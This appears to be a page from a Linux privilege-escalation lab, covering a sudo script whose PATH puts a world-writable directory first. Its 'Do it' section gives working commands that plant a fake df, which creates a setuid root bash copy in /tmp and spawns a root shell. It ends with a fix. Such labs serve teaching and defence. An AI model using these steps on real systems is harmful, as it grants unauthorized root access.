# C04 · Station C — sudo script sets PATH · ★★☆☆

> [[Chapter-04-Overview]] · Previous: [[C04-Station-B-Cron-PATH]] · Next: [[C04-Station-D-Service-PATH]]
> Host: `target-path` · script: `/opt/admin/disk-check.sh`

`secure_path` throws away your `PATH`. The script then sets its own, with `/opt/admin/bin` first, and calls `df`. You cannot edit the script. You can write the directory.

## Spot it

```bash
sudo -l
cat /opt/admin/disk-check.sh
ls -ld /opt/admin/bin
```

The rule is `NOPASSWD: /opt/admin/disk-check.sh`. The script is mode `0755`. The `bin` directory is mode `0777`.

## Do it

```bash
cat > /opt/admin/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /opt/admin/bin/df
sudo /opt/admin/disk-check.sh
/tmp/rb -p
```

## Why

Sudo runs the script as root. `export PATH="/opt/admin/bin:/usr/bin:/bin"` makes `df` resolve to your file. Your file is already root.

## Fix

Call `/usr/bin/df` and delete the `export PATH` line. `chmod 755 /opt/admin/bin`.
